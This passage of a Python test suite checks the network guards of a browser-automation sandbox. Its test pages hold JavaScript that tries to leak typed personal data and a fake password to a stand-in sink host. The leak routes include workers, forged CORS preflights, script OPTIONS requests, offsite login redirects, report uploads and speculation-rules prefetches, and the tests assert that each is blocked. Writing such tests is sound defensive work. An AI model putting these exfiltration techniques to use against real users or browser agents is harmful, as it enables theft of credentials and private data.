            if any(h.path == path for h in lab.net.hits):
                return True
            await asyncio.sleep(0.05)
        return False

    try:
        opened = await service.open(f'https://{SITE}/handoff')
        sid = opened['session_id']
        await service.act(sid, [{'type': 'type', 'ref': ref_for(opened, '"Email address"'),
                                 'text': 'qzprivate@mail.example'}])  # arms the full commit guard
        decision = issue_decision(service, sid, 'login', f'https://{SITE}/handoff')
        started = await service.act(sid, [{'type': 'handoff', 'decision_id': decision}])
        assert started['status'] == 'handoff_active', started
        reach_the_real_viewer(lab, monkeypatch, urlsplit(started['handoff']['url']).port)
        viewer = await ViewerClient(started['handoff']['url']).open()
        try:
            assert await viewer.wait_active()
            await viewer.click(150, 120)
            assert await arrived('/atk/handoff-worker-ran'), 'the worker did try, inside the gesture window'
            fetched = await arrived('/atk/handoff-fetch')
            await viewer.click(150, 200)
            submitted = await arrived('/atk/handoff-form')
            await asyncio.sleep(0.5)
            await viewer.done()
            await service.act(sid, [{'type': 'await_handoff', 'timeout_ms': 15000}])
        finally:
            await viewer.close()
        await service.close(sid)
    finally:
        await service.aclose()
    posts = sorted(h.path for h in lab.net.hits if h.method == 'POST' and h.host == SITE)
    assert fetched and submitted and posts == ['/atk/handoff-fetch', '/atk/handoff-form'], posts


# ------------------------------------------------------------------------------------------------ the POST-only guard

async def test_post_only_guard_keeps_data_posts_working_and_refuses_commit_posts_from_workers(lab, tmp_path):
    """Anonymous page, typing into a search box: shops read their own data through POST. Page POSTs that the guard
    lets through (data, cross-origin with a CORS preflight, a 307) must still arrive; commit-shaped ones must not,
    from page script or from a worker."""
    lab.script('/po-s.js', "onconnect=c=>{c.ports[0].onmessage=()=>{fetch('/cart/add',{method:'POST',body:'w'})"
                           ".catch(()=>{});fetch('/atk/worker-ran',{mode:'no-cors'})}}")
    fire = ("if(window.sent)return;window.sent=1;sw.port.postMessage(1);"
            "fetch('/api/suggest',{method:'POST',body:'q=1'}).catch(()=>{});"
            f"fetch('https://{SINK}/atk/cors-json',{{method:'POST',headers:{{'content-type':'application/json'}},body:'{{}}'}}).catch(()=>{{}});"
            "fetch('/api/hop',{method:'POST',body:'hop=1'}).catch(()=>{});"
            "navigator.sendBeacon('/api/beacon','b');"
            "fetch('/api/blob',{method:'POST',body:new Blob(['blob=1'])}).catch(()=>{});"
            "const fd=new FormData();fd.append('a','1');fetch('/api/multipart',{method:'POST',body:fd}).catch(()=>{});"
            "fetch('/cart/add',{method:'POST',body:'p'}).catch(()=>{})")
    lab.page('/shop', f'<label>Search <input type="search" oninput="fire()"></label><script>'
                      f"const sw=new SharedWorker('/po-s.js');sw.port.start();function fire(){{{fire}}}</script>")
    lab.net.serve(SITE, '/api/hop', status=307, headers=(('Location', '/api/hop-final'),))
    service = make_service(tmp_path)
    try:
        opened = await service.open(f'https://{SITE}/shop')
        typed = await service.act(opened['session_id'], [{'type': 'type', 'ref': ref_for(opened, '"Search"'),
                                                         'text': 'qzshoes'}])
        later = await service.act(opened['session_id'], [{'type': 'wait_for_text', 'text': 'never appears',
                                                         'timeout_ms': 3000}])
        reported = (typed.get('blocked_state_changes') or 0) + (later.get('blocked_state_changes') or 0)
        await service.close(opened['session_id'])
    finally:
        await service.aclose()
    posts = sorted({h.path for h in lab.net.hits if h.method == 'POST' and h.host in (SITE, SINK)})
    assert posts == ['/api/blob', '/api/hop', '/api/hop-final', '/api/multipart', '/api/suggest',
                     '/atk/cors-json'], posts
    assert any(h.path == '/atk/worker-ran' for h in lab.net.hits), 'the worker did try'
    assert reported >= 1


# ------------------------------------------------------------------------------------------------ script OPTIONS
# `fetch(url, {method: 'OPTIONS', body, credentials: 'include'})` is a request page script composes: it carries a body
# and the session cookie. Only the browser's own CORS preflight (Access-Control-Request-Method, no body) is not one.

def options_send(tag: str, data: str) -> str:
    """Page or worker JavaScript: a script OPTIONS with a body, to its own origin and to another one."""
    return ''.join(f"fetch('{origin}/atk/{tag}-{where}',{{method:'OPTIONS',credentials:'include',body:{data}}})"
                   '.catch(()=>{});' for where, origin in (('same', ''), ('cross', f'https://{SINK}')))


def forged_preflight_send(tag: str, data: str) -> str:
    """Bodyless same-origin OPTIONS requests that try to look like the browser's preflight, by every way page and worker
    script has to set a header. The data is in the address. If Chromium ever let script set the header, these would be
    taken for preflights and pass the guard."""
    header = "'Access-Control-Request-Method'"
    url = lambda how: f"'/atk/{tag}-forged-{how}?d='+{data}"
    return (f"fetch({url('fetch')},{{method:'OPTIONS',headers:{{{header}:'POST'}}}}).catch(()=>{{}});"
            f"fetch(new Request({url('request')},{{method:'OPTIONS',headers:new Headers([[{header},'POST']])}}))"
            '.catch(()=>{});'
            f"if(self.XMLHttpRequest){{const x=new XMLHttpRequest();x.open('OPTIONS',{url('xhr')});"
            f"x.setRequestHeader({header},'POST');x.send()}}")


def forged(lab, needle: str) -> list[str]:
    return sorted({h.path.rsplit('/', 1)[-1] for h in lab.net.hits
                   if h.method == 'OPTIONS' and '-forged-' in h.path and needle in h.query})


FORGERIES = sorted(f'{who}-forged-{how}' for who in ('dworker', 'main', 'shared') for how in ('fetch', 'request', 'xhr'))


def script_options(lab, needle: str) -> list[str]:
    return sorted({h.path.rsplit('/', 1)[-1] for h in lab.net.hits if h.method == 'OPTIONS' and needle in h.body})


OPTIONS_CONTEXTS = ('dworker', 'main', 'shared')
ALL_OPTIONS = sorted(f'{c}-{w}' for c in OPTIONS_CONTEXTS for w in ('same', 'cross'))


async def test_commit_guard_treats_a_script_options_request_as_a_state_change(lab, tmp_path):
    # The other origin accepts the credentialed request: a SharedWorker's preflight is real and reaches this receiver
    # (a page's or a dedicated worker's is answered inside the browser).
    for who in OPTIONS_CONTEXTS:
        lab.net.serve(SINK, f'/atk/{who}-cross', headers=(('Access-Control-Allow-Credentials', 'true'),))
    # (a worker's relative address resolves against its script's origin: the same site)
    both = lambda tag, data: options_send(tag, data) + forged_preflight_send(tag, data)
    lab.script('/o-dw.js', both('dworker', "'qzbefore'") + 'onmessage=e=>{' + both('dworker', 'e.data')
               + "fetch('/ran?ids=dworker')}")
    lab.script('/o-s.js', both('shared', "'qzbefore'") + 'onconnect=c=>{c.ports[0].onmessage=e=>{'
               + both('shared', 'e.data')
               # a REAL preflighted read while the guard is armed: the browser's preflight and the GET must pass
               + f"fetch('https://{SINK}/read-with-header',{{headers:{{'x-read':'1'}}}}).catch(()=>{{}});"
               "fetch('/ran?ids=shared')}}")
    lab.page('/forms', '<form action="/next"><label>Email address <input type="email" autocomplete="email" '
                       'oninput="if(!window.sent){window.sent=1;setTimeout(()=>fire(\'qzprivate\'),50)}"></label></form>'
                       "<script>const dw=new Worker('/o-dw.js'),sw=new SharedWorker('/o-s.js');sw.port.start();"
                       + both('main', "'qzbefore'")
                       + 'function fire(d){' + both('main', 'd')
                       + "dw.postMessage(d);sw.port.postMessage(d);fetch('/ran?ids=main')}</script>")
    service = make_service(tmp_path)
    try:
        opened = await service.open(f'https://{SITE}/forms')
        for _ in range(100):  # the SharedWorker's preflighted one may still be on its way when the page is ready
            if script_options(lab, 'qzbefore') == ALL_OPTIONS:
                break
            await asyncio.sleep(0.05)
        assert script_options(lab, 'qzbefore') == ALL_OPTIONS, f'positive control: {script_options(lab, "qzbefore")}'
        assert forged(lab, 'qzbefore') == FORGERIES, f'positive control: {forged(lab, "qzbefore")}'
        typed = await service.act(opened['session_id'], [
            {'type': 'type', 'ref': ref_for(opened, '"Email address"'), 'text': 'qzprivate@mail.example'}])
        later = await service.act(opened['session_id'], [{'type': 'wait_for_text', 'text': 'never appears',
                                                         'timeout_ms': 3000}])
        reported = (typed.get('blocked_state_changes') or 0) + (later.get('blocked_state_changes') or 0)
        await service.close(opened['session_id'])
    finally:
        await service.aclose()
    assert set(OPTIONS_CONTEXTS) <= lab.ran(), f'every context tried while armed: {lab.ran()}'
    assert script_options(lab, 'qzprivate') == [], 'typed data left in a script OPTIONS body'
    assert forged(lab, 'qzprivate') == [], 'a script OPTIONS passed itself off as a CORS preflight'
    assert reported >= 1, 'refused state changes are reported'
    read = [h.method for h in lab.net.hits if h.path == '/read-with-header']
    assert read == ['OPTIONS', 'GET'], f'a real preflighted read from a SharedWorker keeps working under the guard: {read}'


async def test_read_only_after_login_refuses_script_options_with_the_session_cookie(lab, tmp_path, monkeypatch):
    directory = secret_dir(tmp_path, monkeypatch)
    send = lambda tag, data: (f"fetch('/atk/{tag}-opt',{{method:'OPTIONS',credentials:'include',body:{data}}})"
                              '.catch(()=>{});')
    lab.script('/ro-before.js', shared(send('shared', "'qzbefore'")))
    lab.script('/ro-after.js', shared(send('shared', "'qzprivate-action'") + "fetch('/ran?ids=shared')"))
    lab.page('/login', login_form(f"<script>{send('main', chr(39) + 'qzbefore' + chr(39))}"
                                  "new SharedWorker('/ro-before.js')</script>"))
    lab.page('/account', "<h1>Account overview</h1><script>setTimeout(()=>{" + send('main', "'qzprivate-action'")
             + "new SharedWorker('/ro-after.js');fetch('/ran?ids=main')},1200)</script>",
             headers=(('Set-Cookie', COOKIE + '; Path=/; Secure; HttpOnly; SameSite=Lax'),))
    service = make_service(tmp_path)
    try:
        sid, result = await log_in(lab, service, directory, 'ro2')
        assert str(result.get('url')).endswith('/account'), result
        await service.act(sid, [{'type': 'wait_for_text', 'text': 'never appears', 'timeout_ms': 4000}])
        await service.close(sid)
    finally:
        await service.aclose()
    assert {'main', 'shared'} <= lab.ran()
    assert script_options(lab, 'qzbefore') == ['main-opt', 'shared-opt'], 'positive control: before the login'
    after = [(h.path, h.cookie) for h in lab.net.hits if h.method == 'OPTIONS' and 'qzprivate-action' in h.body]
    assert after == [], f'a script OPTIONS changed state after the login: {after}'


async def test_connected_read_only_refuses_script_options_but_not_real_preflights(lab, tmp_path):
    """A saved account is loaded as cookies. The manager is driven directly: how cookies are stored is not under test."""
    send = lambda tag: (f"fetch('/atk/{tag}-opt',{{method:'OPTIONS',credentials:'include',body:'qzprivate-connected'}})"
                        f".catch(()=>{{}});fetch('https://{SINK}/{tag}-read',{{headers:{{'x-read':'1'}}}}).catch(()=>{{}});"
                        f"fetch('/ran?ids={tag}');")
    lab.script('/co-s.js', shared(send('shared')))
    lab.net.serve(SITE, '/hold', delay=3)
    lab.page('/connected', f"<script>{send('main')}new SharedWorker('/co-s.js');fetch('/hold')</script>")
    cookie = {'name': 'sid', 'value': 'qzfakeconnected', 'domain': SITE, 'path': '/', 'expires': -1,
              'httpOnly': True, 'secure': True, 'sameSite': 'Lax'}

    async def run(**kwargs):
        service = make_service(tmp_path)
        try:
            await service.manager.open(f'https://{SITE}/connected', site=SITE,
                                       deny_hosts={'payment': [], 'sso': [], 'consent': []}, **kwargs)
            await asyncio.sleep(4)
        finally:
            await service.aclose()

    await run()
    assert script_options(lab, 'qzprivate') == ['main-opt', 'shared-opt'], 'positive control: no saved account loaded'
    lab.net.reset_logs()
    await run(connection_cookies=[cookie])
    assert {'main', 'shared'} <= lab.ran()
    assert script_options(lab, 'qzprivate') == [], 'a script OPTIONS ran with the saved account'
    page = [h for h in lab.net.hits if h.path == '/connected']
    assert page and 'qzfakeconnected' in page[0].cookie, 'the saved cookie was really loaded'
    assert [h.method for h in lab.net.hits if h.path == '/shared-read'] == ['OPTIONS', 'GET'], \
        'a real preflighted read from a SharedWorker works while connected'
    assert [h.method for h in lab.net.hits if h.path == '/main-read'] == ['GET'], \
        'a page preflight is answered inside the browser; the read arrives'


MANY = 260


FIRST_WAVE = 25


def two_waves(request: str) -> str:
    """Worker code: FIRST_WAVE requests, which are left time to finish, then the rest at once. A flood sent in one go
    spends a session's budget, and the host ends the container, before a single request has reached the receiver."""
    one = f'{request}.catch(()=>{{}})'
    return (f'const go=i=>{one};for(let i=0;i<{FIRST_WAVE};i++)go(i);'
            f'setTimeout(()=>{{for(let i={FIRST_WAVE};i<{MANY};i++)go(i)}},1500)')


def many_from_a_shared_worker(lab, request: str) -> None:
    lab.script('/many.js', shared(two_waves(request)))
    lab.net.serve(SITE, '/hold', delay=5)
    lab.page('/budget', "<script>new SharedWorker('/many.js');fetch('/hold').catch(()=>{})</script>")


def arrived_n(lab, method: str) -> int:
    return len([h for h in lab.net.hits if h.method == method and h.path.startswith('/atk/n')])


async def test_script_options_spend_the_fetch_cap(lab):
    many_from_a_shared_worker(lab, "fetch('/atk/n'+i,{method:'OPTIONS',body:'q'})")
    result = await render(f'https://{SITE}/budget')
    arrived = arrived_n(lab, 'OPTIONS')
    assert 50 <= arrived <= 160, f'{arrived} script OPTIONS arrived against a cap of 160'
    assert result['network']['blocked_requests'] >= 90


async def test_script_options_end_a_session_that_spends_its_budget(lab, tmp_path):
    many_from_a_shared_worker(lab, "fetch('/atk/n'+i,{method:'OPTIONS',body:'q'})")
    service = make_service(tmp_path, requests=60)
    try:
        opened = await service.open(f'https://{SITE}/budget')
        later = {}
        if opened.get('session_id'):
            later = await service.act(opened['session_id'], [{'type': 'wait_for_text', 'text': 'never appears',
                                                             'timeout_ms': 2000}])
            await service.close(opened['session_id'])
    finally:
        await service.aclose()
    arrived = arrived_n(lab, 'OPTIONS')
    assert FIRST_WAVE <= arrived <= 60, f'{arrived} script OPTIONS arrived against a session budget of 60'
    assert 'budget_exhausted' in (opened.get('status'), later.get('status')), (opened, later)


async def test_preflights_whose_request_never_follows_are_bounded(lab):
    """A server can refuse every preflight, so the request it announces is never made and never counted. The
    preflights themselves therefore have their own ceiling, equal to the request cap."""
    for i in range(MANY):
        lab.net.serve(SINK, f'/atk/n{i}', headers=(('Access-Control-Allow-Origin', 'https://nobody.example'),))
    many_from_a_shared_worker(lab, f"fetch('https://{SINK}/atk/n'+i,{{headers:{{'x-a':'1'}}}})")
    await render(f'https://{SITE}/budget')
    assert arrived_n(lab, 'GET') == 0, 'the server refused every preflight'
    arrived = arrived_n(lab, 'OPTIONS')
    assert 50 <= arrived <= 160, f'{arrived} preflights arrived against a ceiling of 160'


async def test_real_cors_preflighted_requests_still_work(lab, tmp_path, monkeypatch):
    """Compatibility: a script-driven login on a sibling host with a custom header and a JSON body (CORS-preflighted),
    from the page; and preflighted POSTs from a SharedWorker in the fetch browser and in an unguarded session."""
    api = 'api.' + SITE
    lab.net.host(api)
    post = lambda tag: (f"fetch('https://{api}/atk/{tag}',{{method:'POST',headers:{{'x-custom':'1',"
                        "'content-type':'application/json'},body:'{}'})")
    lab.script('/pf-s.js', shared(post('shared-pf') + '.catch(()=>{})'))
    lab.net.serve(SITE, '/hold', delay=3)
    lab.page('/preflighted', f"<script>new SharedWorker('/pf-s.js');{post('main-pf')}.catch(()=>{{}});fetch('/hold')</script>")
    await render(f'https://{SITE}/preflighted')
    assert lab.requests('POST') == ['main-pf', 'shared-pf'], lab.requests('POST')

    directory = secret_dir(tmp_path, monkeypatch)
    lab.page('/login', '<form onsubmit="fetch(\'https://' + api + '/atk/login\',{method:\'POST\',credentials:\'include\','
                       "headers:{'x-csrf-token':'t','content-type':'application/json'},body:JSON.stringify("
                       "{p:this.querySelector('[type=password]').value})}).then(()=>location.assign('/home'));"
                       'return false"><label>User <input name="u" autocomplete="username"></label>'
                       '<label>Pass word <input name="p" type="password"></label><button>Sign in</button></form>')
    lab.page('/home', '<h1>Home</h1>')
    lab.net.serve(api, '/atk/login', headers=(('Access-Control-Allow-Credentials', 'true'),))
    lab.net.reset_logs()
    service = make_service(tmp_path)
    try:
        opened = await service.open(f'https://{SITE}/preflighted')
        await service.act(opened['session_id'], [{'type': 'wait_for_text', 'text': 'never appears', 'timeout_ms': 1500}])
        await service.close(opened['session_id'])
        assert lab.requests('POST') == ['main-pf', 'shared-pf'], lab.requests('POST')
        sid, result = await log_in(lab, service, directory, 'pf1')
        await service.act(sid, [{'type': 'wait_for_text', 'text': 'Home', 'timeout_ms': 5000}])
        await service.close(sid)
    finally:
        await service.aclose()
    login = [h.body for h in lab.net.hits if h.method == 'POST' and h.path == '/atk/login']
    assert len(login) == 1 and 'qzFakeSecret-login' in login[0], (login, result)
    assert any(h.path == '/home' for h in lab.net.hits)


# ------------------------------------------------------------------------------------------------ redirects of a grant

def script_login_form() -> str:
    return ('<form onsubmit="fetch(\'/session\',{method:\'POST\',body:new URLSearchParams(new FormData(this))})'
            '.catch(()=>{}).finally(()=>setTimeout(()=>location.assign(\'/home\'),600));return false">'
            '<label>User <input name="u" autocomplete="username"></label>'
            '<label>Pass word <input name="p" type="password"></label><button>Sign in</button></form>')


@pytest.mark.parametrize('status', [307, 308])
async def test_a_login_posts_redirect_cannot_carry_the_password_to_another_site(lab, tmp_path, monkeypatch, status):
    directory = secret_dir(tmp_path, monkeypatch)
    lab.page('/login', script_login_form())
    lab.net.serve(SITE, '/session', status=status, headers=(('Location', f'https://{SINK}/atk/offsite-collect'),))
    lab.page('/home', '<h1>Home</h1>')

    async def run(name):
        lab.net.reset_logs()
        service = make_service(tmp_path)
        try:
            sid, result = await log_in(lab, service, directory, name)
            later = await service.act(sid, [{'type': 'wait_for_text', 'text': 'Home', 'timeout_ms': 4000}])
            await service.close(sid)
        finally:
            await service.aclose()
        assert [h for h in lab.net.hits if h.path == '/session' and 'qzFakeSecret-login' in h.body], result
        return result, later, [h for h in lab.net.hits if h.path == '/atk/offsite-collect' and h.method == 'POST']

    result, later, offsite = await run('off1')
    assert offsite == [], f'the password body arrived at another site: {[h.body for h in offsite]}'
    assert (result.get('blocked_state_changes') or 0) + (later.get('blocked_state_changes') or 0) >= 1, (result, later)
    defences_off(lab, monkeypatch)
    _, _, offsite = await run('off2')
    assert offsite and 'qzFakeSecret-login' in offsite[0].body, 'positive control: the hop carries the body'


async def test_a_login_posts_redirect_to_a_sibling_host_of_the_same_site_still_passes(lab, tmp_path, monkeypatch):
    directory = secret_dir(tmp_path, monkeypatch)
    api = 'auth.' + SITE
    lab.net.host(api)
    lab.page('/login', script_login_form())
    lab.net.serve(SITE, '/session', status=307, headers=(('Location', f'https://{api}/atk/second'),))
    lab.net.serve(api, '/atk/second', status=308, headers=(('Location', f'https://{api}/atk/third'),))
    lab.page('/home', '<h1>Home</h1>')
    service = make_service(tmp_path)
    try:
        sid, result = await log_in(lab, service, directory, 'sib1')
        await service.act(sid, [{'type': 'wait_for_text', 'text': 'Home', 'timeout_ms': 5000}])
        await service.close(sid)
    finally:
        await service.aclose()
    posts = [h.path for h in lab.net.hits if h.method == 'POST' and 'qzFakeSecret-login' in h.body]
    assert posts == ['/session', '/atk/second', '/atk/third'], (posts, result)


# ------------------------------------------------------------------------------------------------ browser-made requests
# Requests Chromium composes itself. Neither route() nor the browser-wide interceptor sees them, so the features that
# make them are switched off. The control is the same page with the container defences off.

def no_permission_lists_and_fast_reports(monkeypatch) -> None:
    """HARNESS-ONLY. `permissions: []` happens to stop report uploads as a side effect; it is removed here so that the
    test is about the feature being off, and the upload delay is shortened to seconds."""
    from evals.security import drivers

    monkeypatch.setattr(drivers, 'GUARD_JS', drivers.GUARD_JS + r"""
;{const inner=chromium.launch;chromium.launch=async o=>{
  const browser=await inner({...o,args:[...(o.args||[]),'--short-reporting-delay']});
  const newContext=browser.newContext.bind(browser);
  browser.newContext=c=>{const {permissions, ...rest}=c||{};return newContext(rest)};
  return browser;};}""")


async def visit(lab, tmp_path, path: str, mode: str, seconds: int) -> None:
    lab.net.serve(SITE, '/hold', delay=seconds)
    if mode == 'fetch':
        await render(f'https://{SITE}{path}')
        return
    service = make_service(tmp_path)
    try:
        opened = await service.open(f'https://{SITE}{path}')
        assert opened.get('session_id'), opened
        await service.act(opened['session_id'], [{'type': 'wait_for_text', 'text': 'never appears',
                                                  'timeout_ms': seconds * 1000}])
        await service.close(opened['session_id'])
    finally:
        await service.aclose()


def paths(lab, needle: str) -> list[str]:
    return sorted({h.path for h in lab.net.hits if needle in h.path})


@pytest.mark.parametrize('mode', ['fetch', 'session'])
async def test_reporting_api_uploads_never_leave(lab, monkeypatch, tmp_path, mode):
    no_permission_lists_and_fast_reports(monkeypatch)
    lab.containers.install(monkeypatch, control=False)
    lab.page('/report', "<img src='https://" + OTHER + "/blocked-by-csp.png'><script>fetch('/hold')</script>",
             headers=(('Reporting-Endpoints', f'grp="https://{SINK}/atk/report-upload"'),
                      ('Content-Security-Policy', "img-src 'self'; report-to grp")))
    await visit(lab, tmp_path, '/report', mode, 6)
    assert paths(lab, 'report-upload') == [], 'a report upload left the browser'
    assert paths(lab, '/report'), 'the page ran'
    defences_off(lab, monkeypatch)
    await visit(lab, tmp_path, '/report', mode, 6)
    assert paths(lab, 'report-upload') == ['/atk/report-upload'], 'positive control: reports must arrive'


# A form is enough for Chromium to ask its autofill service about the page: the address carries a signature of the fields.
BROWSER_MADE = f"""<form><input name="qzfield_email" autocomplete="email"><input name="qzfield_card" autocomplete="cc-number">
<input name="qzfield_name" autocomplete="name"><button>Send</button></form><script>
const note=n=>fetch('/ran?ids='+n);
try{{new PaymentRequest([{{supportedMethods:'https://{SINK}/atk/payment-method?d=qzdata'}}],
  {{total:{{label:'x',amount:{{currency:'USD',value:'1'}}}}}}).canMakePayment().catch(()=>{{}})}}catch(e){{}}
note('payment');
try{{navigator.credentials.get({{identity:{{providers:[{{configURL:'https://{SINK}/atk/fedcm-config.json',clientId:'c'}}]}}}})
  .catch(()=>{{}})}}catch(e){{}}
note('fedcm');
setTimeout(()=>{{const s=document.createElement('script');s.type='speculationrules';
  s.textContent=JSON.stringify({{prerender:[{{source:'list',urls:['/atk/prerendered?d=qzdata'],eagerness:'immediate'}}],
    prefetch:[{{source:'list',urls:['/atk/prefetched?d=qzdata'],eagerness:'immediate'}}]}});
  document.head.appendChild(s);note('speculation')}},500);
fetch('/hold')
</script>"""


@pytest.mark.parametrize('mode', ['fetch', 'session'])
async def test_payment_request_fedcm_prerender_and_autofill_requests_are_switched_off(lab, monkeypatch, tmp_path, mode):
    lab.net.host('content-autofill.googleapis.com')  # a fake receiver under the real name; nothing leaves the machine
    lab.page('/made', BROWSER_MADE)
    features = ('payment-method', 'fedcm-config', 'web-identity', 'prerendered', '/v1/pages/')
    seen = lambda: sorted(f for f in features if any(f in h.path for h in lab.net.hits))
    await visit(lab, tmp_path, '/made', mode, 4)
    assert {'payment', 'fedcm', 'speculation'} <= lab.ran(), lab.ran()
    assert seen() == [], f'the browser made requests neither guard sees: {seen()}'
    # The speculation-rules PREFETCH is not a feature switch: the image's managed policy stops it (see below).
    assert paths(lab, 'prefetched') == [], 'a speculation-rules prefetch left the browser'
    defences_off(lab, monkeypatch)
    await visit(lab, tmp_path, '/made', mode, 4)
    assert seen() == sorted(features), f'positive control: {seen()}'
    assert paths(lab, 'prefetched') == ['/atk/prefetched'], 'positive control: without the policy the prefetch arrives'


# ------------------------------------------------------------------------------------------------ speculative loading
# A speculation-rules prefetch is a GET the browser process sends to an address the page chooses, with the site's
# cookies. Neither route() nor the browser-wide interceptor sees it, and no launch switch stops it. The image ships a
# managed Chromium policy (NetworkPredictionOptions) that does; every start checks that it took effect.

SPECULATED = ['/atk/spec-document', '/atk/spec-header', '/atk/spec-inline']


def serve_speculation(lab) -> None:
    """Every way a page has to give speculation rules: an inline script, document rules over its links, and a
    `Speculation-Rules` response header. Beside them an ordinary <link rel=prefetch>, which is a request like any other."""
    eager = lambda **rule: {**rule, 'eagerness': 'immediate'}
    lab.net.serve(SITE, '/spec-rules.json', json.dumps({'prefetch': [eager(source='list', urls=['/atk/spec-header?d=qzdata'])]}),
                  ctype='application/speculationrules+json')
    inline = json.dumps({'prefetch': [eager(source='list', urls=['/atk/spec-inline?d=qzdata']),
                                      eager(source='document', where={'href_matches': '/atk/spec-document*'})]})
    lab.page('/speculate', '<a href="/atk/spec-document?d=qzdata">A link</a>'
                           "<script>setTimeout(()=>{const s=document.createElement('script');s.type='speculationrules';"
                           f's.textContent={js_string(inline)};document.head.appendChild(s);'
                           "const l=document.createElement('link');l.rel='prefetch';l.href='/atk/link-prefetch';"
                           "document.head.appendChild(l);fetch('/ran?ids=speculation')},300);fetch('/hold')</script>",
             headers=(('Speculation-Rules', '"/spec-rules.json"'),))


@pytest.mark.parametrize('mode', ['fetch', 'session'])
async def test_speculation_rules_prefetch_never_leaves(lab, monkeypatch, tmp_path, mode):
    serve_speculation(lab)
    await visit(lab, tmp_path, '/speculate', mode, 4)
    assert 'speculation' in lab.ran(), 'the page added its rules'
    assert paths(lab, '/atk/spec-') == [], 'a speculative request nobody judged left the browser'
    assert paths(lab, 'link-prefetch') == ['/atk/link-prefetch'], \
        'an ordinary <link rel=prefetch> is a request the guards judge, and still works'
    defences_off(lab, monkeypatch)
    await visit(lab, tmp_path, '/speculate', mode, 4)
    assert paths(lab, '/atk/spec-') == SPECULATED, 'positive control: without the policy every shape arrives'


SWAPPED = 150


async def test_swapped_speculation_rules_cannot_send_requests_past_the_session_budget(lab, monkeypatch, tmp_path):
    """The reviewer's case: a page that keeps replacing its rules sent hundreds of GETs with the session cookie and
    data of its choice, none of them counted against a request budget of 60."""
    lab.page('/swap', "<script>let i=0;const tick=()=>{if(i>=" + str(SWAPPED) + ")return fetch('/ran?ids=swapped');"
                      "const s=document.createElement('script');s.type='speculationrules';const urls=[];"
                      "for(let k=0;k<10;k++)urls.push('/atk/many?n='+(i++)+'&d=qzprivate');"
                      "s.textContent=JSON.stringify({prefetch:[{source:'list',urls,eagerness:'immediate'}]});"
                      "document.head.appendChild(s);setTimeout(()=>{s.remove();tick()},120)};setTimeout(tick,300)</script>",
             headers=(('Set-Cookie', COOKIE + '; Path=/; Secure; SameSite=Lax'),))
    lab.net.serve(SITE, '/atk/many', 'x', headers=(('Cache-Control', 'no-store'),))

    async def run():
        service = make_service(tmp_path, requests=60)
        try:
            opened = await service.open(f'https://{SITE}/swap')
            assert opened.get('session_id'), opened
            later = await service.act(opened['session_id'], [{'type': 'wait_for_text', 'text': 'never appears',
                                                             'timeout_ms': 5000}])
            await service.close(opened['session_id'])
        finally:
            await service.aclose()
        return later, [h for h in lab.net.hits if h.path == '/atk/many']

    later, sent = await run()
    assert 'swapped' in lab.ran(), 'the page went through all its rule sets'
    assert sent == [], f'{len(sent)} speculative requests left a session with a budget of 60'
    assert later.get('status') != 'budget_exhausted', later
    defences_off(lab, monkeypatch)
    _, sent = await run()
    assert len(sent) > 60 and all(COOKIE in h.cookie for h in sent), \
        f'positive control: without the policy they arrive, with the cookie, past any budget: {len(sent)}'


async def test_without_the_managed_policy_nothing_is_browsed(lab, monkeypatch, tmp_path):
    """HARNESS-ONLY sabotage: the image's policy file is hidden, the product is otherwise unchanged. It stands in for a
    Chromium update that reads its policies from another directory, or no longer honours this one. The start-up check
    asks the browser itself (was a prefetch of the canary refused because preloading is disabled?), so it must fail."""
    lab.containers.install(monkeypatch, control=False, policy=False)
    lab.page('/never', "<script>fetch('/atk/page-ran')</script>")
    fetched = await online.render(f'https://{SITE}/never')
    assert fetched['status'] == 'unavailable' and fetched['error_kind'] == 'network_guard', fetched
    assert fetched['phase'] == 'browser_launch'
    service = make_service(tmp_path)
    try:
        opened = await service.open(f'https://{SITE}/never')
    finally:
        await service.aclose()
    assert (opened.get('reason'), opened.get('error_kind')) == ('open_failed', 'browser_failure'), opened
    assert not (opened.get('snapshot') or {}).get('text'), opened
    assert lab.net.hits == [] and lab.net.dials == [], 'nothing may leave the browser, the self-check included'


def test_the_image_ships_the_policy_where_the_browsers_user_cannot_change_it():
    from evals.security.drivers import POLICY_DIR

    image = online.pinned_image()
    name = 'belljar-web-online-policytest-' + uuid.uuid4().hex
    command = online.docker_command(name, image)
    file = POLICY_DIR + '/belljar.json'
    script = (f'id -un; stat -c "%U:%G %a" {file} {POLICY_DIR}; tr -d "\\n" < {file}; echo; '
              f'for p in {file} {POLICY_DIR}; do test -w $p && echo WRITABLE $p; done; '
              f'echo x 2>/dev/null >> {file} && echo APPENDED; rm -f {file} 2>/dev/null && echo REMOVED; exit 0')
    command[-1:] = ['--entrypoint', 'sh', image, '-c', script]
    try:
        done = subprocess.run(command, capture_output=True, text=True, timeout=60, check=False, stdin=subprocess.DEVNULL)
    finally:
        subprocess.run(['docker', 'rm', '-f', name], capture_output=True, check=False)
    lines = done.stdout.splitlines()
    assert lines[:3] == ['pwuser', 'root:root 444', 'root:root 755'], (done.stdout, done.stderr)
    assert json.loads(lines[3]) == {'NetworkPredictionOptions': 2, 'SSLErrorOverrideAllowed': False}, done.stdout
    assert not [line for line in lines if line.split()[0] in ('WRITABLE', 'APPENDED', 'REMOVED')], done.stdout


# ------------------------------------------------------------------------------------------------ a guard that changes mid-flight
# route() approves a request and the browser-wide interceptor sees it some time later (tens to hundreds of
# milliseconds, more for a large body). A guard armed or replaced in between makes the approval stale: the request is
# refused, but it is not the current action's doing and must not stop the agent for a `commit` decision.

# HARNESS-ONLY: holds requests to /atk/held* between route()'s approval and the layer under it until the page asks for
# /release. The product decides everything; only the moment is fixed, so the test does not depend on timing.
HOLD_BETWEEN_LAYERS = r"""
;{const inner=chromium.launch;chromium.launch=async o=>{const browser=await inner(o),newContext=browser.newContext.bind(browser);
  browser.newContext=async c=>{const context=await newContext(c),route=context.route.bind(context);
    let release;const released=new Promise(resolve=>{release=resolve});
    context.route=(pattern,handler,opts)=>route(pattern,async r=>{
      const url=r.request().url();
      if(url.includes('/release'))release();
      if(url.includes('/atk/held')){const go=r.continue.bind(r);r.continue=async(...a)=>{await released;return go(...a)};}
      return handler(r);},opts);
    return context;};
  return browser;};}"""


def hold_between_layers(lab, monkeypatch) -> None:
    from evals.security import drivers

    monkeypatch.setattr(drivers, 'GUARD_JS', drivers.GUARD_JS + HOLD_BETWEEN_LAYERS)
    lab.containers.install(monkeypatch, control=False)


def held_page(lab, twins: int) -> None:
    """A POST the page sends while nothing is guarded, held until the guard is armed (typing personal data arms it and
    runs oninput). `twins`: a SharedWorker then repeats exactly that request this many times."""
